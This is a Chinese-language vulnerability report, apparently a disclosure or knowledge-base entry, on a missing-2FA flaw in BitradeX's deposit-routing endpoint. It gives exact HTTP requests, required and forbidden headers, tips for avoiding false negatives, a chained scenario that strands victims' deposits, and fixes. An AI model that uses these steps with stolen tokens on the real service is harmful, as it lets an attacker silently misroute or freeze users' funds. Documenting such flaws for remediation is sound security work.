# BitradeX 充值落账账户配置免 2FA 持久改写

## 适用面 / 前置

- 端点：`GET|PUT https://<host>/v1/spot/wallet/deposit/config`
- host：`www.bitradex.ai` / `app.bitradex.ai` / `app.bitradex.mobi`（同一后端，交叉回读可互证）
- 凭据：任意未过期的**普通用户**（accountLevel=1）`Authorization: Bearer <accessToken>`。
  不需要管理员；不需要受害者的 GA / 邮箱码 / 短信码；不需要 `faResultId`（DTO `UserDepositConfigUpdateVO` 里根本没有该字段）。
- 必带 App 客户端头：`check_agent: app_traffic`、`device: app`，建议 `lang: en`、`client-lang: zh_CN`；PUT 加 `Content-Type: application/json`。
- **禁带** `user-id` / `account-id` / `tenant-id`：网关把这两个头名当黑名单，命中即 `{"code":499,"msg":"Illegal request."}`。
- 直连：本机有代理时必须 `curl --noproxy '*'` 或 `requests trust_env=False`，否则回包可能被中间层改写（常见假阴性）。

语义：该接口控制「链上充值到账后转入哪个账本」，取值 enum `SPOT / FUTURES / FINANCE`。它是**持久配置**，不是一次性动作——写入后该账户此后所有充值都按新账本落账。

## 最小复现（四步）

### 1) 基线

```http
GET /v1/spot/wallet/deposit/config HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <REDACTED>
check_agent: app_traffic
device: app
lang: en
client-lang: zh_CN
```

```json
HTTP/1.1 200 OK
{"code":0,"msg":"success","msgInfo":[],"data":{"transferToAccount":"SPOT"},"ts":1795199530974}
```

### 2) 无 2FA 改写

```http
PUT /v1/spot/wallet/deposit/config HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <REDACTED>
check_agent: app_traffic
device: app
Content-Type: application/json

{"transferToAccount":"FUTURES"}
```

```json
HTTP/1.1 200 OK
{"code":0,"msg":"success","msgInfo":[],"data":null,"ts":1794552468297}
```

⚠ 回包 `ts` 是 2026-11-13 的**陈旧模板值**，body 里也没有新值，因此**不能凭 PUT 回包判生效**。

### 3) 回读（真正的判据）

- t+2.5s：`GET` 同 URL → `{"data":{"transferToAccount":"FUTURES"}}`
- t+90s：仍为 `FUTURES`（排除网关缓存）
- 跨 host：`app.bitradex.mobi`、`app.bitradex.ai` 同路径 GET 亦均为 `FUTURES` ⇒ 后端已持久化

### 4) 还原

`PUT {"transferToAccount":"SPOT"}` → `code:0`，再 GET 回读确认。

## 判据汇总 / 边界

| 动作 | 结果 | 含义 |
|---|---|---|
| GET 基线 | `{"transferToAccount":"SPOT"}` | 正常读口，可作前后对照 |
| PUT `SPOT`/`FUTURES`/`FINANCE`（无 faResultId） | `code:0` + 回读翻转 | **漏洞成立** |
| PUT `{"transferToAccount":"HACK"}` | HTTP500 `{"code":1,"msg":"failure"}`，配置不变 | 有 enum 校验，但无二次验证 |
| 无 token | HTTP401 | 需要登录态，但**任意**普通用户即可 |
| 带 `user-id`/`account-id` 头 | `{"code":499,"msg":"Illegal request."}` | 网关 499 守卫黑名单 |
| `GET /v1/spot/wallet/deposit/address?id=6` | 地址不变（如 `T...`） | 只改落账路由，未换充值地址 |
| `GET /v1/spot/wallet/deposit/history` | 旧记录 `transferToAccount` 仍为旧值 | 不影响历史，只影响此后充值 |

证伪条件：若换另一个普通用户 token 在同一端点 PUT 被要求 `faResultId`/2FA，或回非 0，或 PUT 后回读仍为旧值 —— 则本漏洞不成立。

## 失败时的常见原因

1. **只发 PUT 看回包就下结论** → 回包是陈旧模板值，必须 GET 回读；跨 host / 跨 ≥90s 回读才算持久化。
2. **带了 user-id / account-id** → 499 Illegal request，看起来像"被修了"，其实是自己触发网关黑名单。
3. **缺 `check_agent: app_traffic` 或 `device: app`** → 500/403，进不到业务层。
4. **走本地/平台代理** → 回包被改写或 TLS 中断，造成假阴性。
5. **token 来自 web 端或已过期** → 401。

## 危害与组合利用

- 一枚泄露/被盗的普通用户 accessToken（或可续期的 refreshToken）即可在用户无感知、无站内信/邮件/短信通知的情况下，静默把该用户此后所有链上充值改道到 `FUTURES` / `FINANCE`。配置只在 `GET /deposit/config` 里可见。
- 与同站已确认的 SPOT→FUTURES_U「扣款成功但期货账本零入账、期货读口恒 0」缺陷组合（见 KB `bitradex-spot-futuresu-transfer-debit-no-credit-fund-strande`）：受害者充值被导向 FUTURES 后可能出现「到账不可见、不可取回」。
- 影响面对所有 accountLevel=1 用户一致，无需管理员、无需用户交互。

## 修复建议

1. 把 `PUT /deposit/config` 纳入资金类敏感操作：要求一次性 `faResultId`（建议 faBizType 与提现同级），并对变更做二次确认 + 站内信/邮件/短信通知。
2. 配置变更留存审计日志，用户端「安全中心-操作记录」可见；给出冷却期或变更后 N 小时内充值仍按旧配置落账的缓冲。
3. 修复期货账本「扣款不入账」，避免与本配置组合导致资金悬空。
4. 对已泄露 token/refreshToken 做全量失效与轮换。
